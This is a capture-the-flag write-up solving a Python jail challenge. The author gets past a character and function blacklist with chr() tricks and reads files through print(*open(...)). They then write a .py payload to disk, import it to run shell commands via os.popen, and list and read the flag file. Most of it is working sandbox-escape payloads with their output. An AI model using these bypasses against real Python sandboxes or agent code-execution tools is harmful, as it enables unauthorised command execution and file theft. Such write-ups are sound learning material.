# Write-up: Code Agent

This challenge is a PyJail with a pretty brutal filter. Looking at the source, it blacklists chars like `.`, `\`, `[`, `]`, `{`, `}`, and `:`. `DISABLE_FUNCTIONS` killed `getattr`, `eval`, `exec`, and several others. The worst part is the string blacklist on `sys`, which completely blocks standard module recovery.

### LFI Attempt

Since `print()` and `open()` were still alive, I started with basic LFI to try and read the flag directly. To bypass the dot `.` filter, I used `chr(46)`. Since I couldn't call `.read()`, I used the unpack operator `*` to spread the file iterator into `print()`.

Tried some classic blind LFI:

```python
>>> print(*open('flag'+chr(46)+'txt'))
[Errno 2] No such file or directory: 'flag.txt'

>>> print(*open('/flag'+chr(46)+'txt'))
[Errno 2] No such file or directory: '/flag.txt'


```

Checked `/proc/self/environ` and got `HOME=/root`, so it's running inside a Docker container. But the flag wasn't in the usual places. The filename was probably randomized, so blind guessing was a dead end. I needed a way to run `ls`.

### RCE via File Write

Getting `os.system()` or `os.popen()` was tricky without dots or `sys`.

Stuck here for a bit until I remembered the `file` kwarg in `print()`. I could just write a payload to a `.py` file on disk and call `__import__()` to get RCE.

I wrote a script to dump the directory listings of `/` and `./` into text files. To bypass the filters, I used `chr(10)` for newlines (`\n`) and `chr(46)` for dots (`.`):

```python
>>> print('import os'+chr(10)+'os'+chr(46)+'popen("ls -la / > outtxt; ls -la > outtxt2")', file=open('a'+chr(46)+'py', 'w'))
None

```

The `None` output meant the file `a.py` was successfully written.

### Execution

Loaded the dropped file via the built-in `__import__`:

```python
>>> __import__('a')
<module 'a' from '/a.py'>

```

The `ls` command executed in the background. I just used the previous LFI trick to read the output:

```python
>>> print(*open('outtxt'))
total 72
 drwxr-xr-x   1 root root 4096 May 10 11:30 .
 drwxr-xr-x   1 root root 4096 May 10 11:30 ..
 -rwxr-xr-x   1 root root    0 May 10 11:19 .dockerenv
 drwxr-xr-x   2 root root 4096 May 10 11:30 __pycache__
 -rw-r--r--   1 root root   58 May 10 11:30 a.py
 lrwxrwxrwx   1 root root    7 Mar  2 21:50 bin -> usr/bin
 drwxr-xr-x   2 root root 4096 Mar  2 21:50 boot
 -rwxr-xr-x   1 root root  964 May 10 08:24 challenge.py
 drwxr-xr-x   5 root root  340 May 10 11:19 dev
 drwxr-xr-x   1 root root 4096 May 10 11:19 etc
 -rw-rw-r--   1 root root   22 May 10 08:24 flagiPNzKm5EByGhdjvU3WhQCMngRMcdyEJZGcgvBFJmE.txt
 drwxr-xr-x   2 root root 4096 Mar  2 21:50 home
 lrwxrwxrwx   1 root root    7 Mar  2 21:50 lib -> usr/lib
 lrwxrwxrwx   1 root root    9 Mar  2 21:50 lib64 -> usr/lib64
 drwxr-xr-x   2 root root 4096 May  5 00:00 media
 drwxr-xr-x   2 root root 4096 May  5 00:00 mnt
 drwxr-xr-x   2 root root 4096 May  5 00:00 opt
 -rw-r--r--   1 root root    0 May 10 11:30 outtxt
 dr-xr-xr-x 732 root root    0 May 10 11:19 proc
 drwx------   2 root root 4096 May  5 00:00 root
 drwxr-xr-x   3 root root 4096 May  5 00:00 run
 lrwxrwxrwx   1 root root    8 Mar  2 21:50 sbin -> usr/sbin
 drwxr-xr-x   2 root root 4096 May  5 00:00 srv
 dr-xr-xr-x  13 root root    0 May 10 09:27 sys
 drwxrwxrwt   2 root root 4096 May  5 00:00 tmp
 drwxr-xr-x   1 root root 4096 May  5 00:00 usr
 drwxr-xr-x   1 root root 4096 May  5 00:00 var

None
```

There it is in the root directory. Final step, just plug the exact filename back into the LFI payload:

```python
>>> print(*open('/flagiPNzKm5EByGhdjvU3WhQCMngRMcdyEJZGcgvBFJmE'+chr(46)+'txt'))
RMCTF{4g3nt1c_ch405!}
```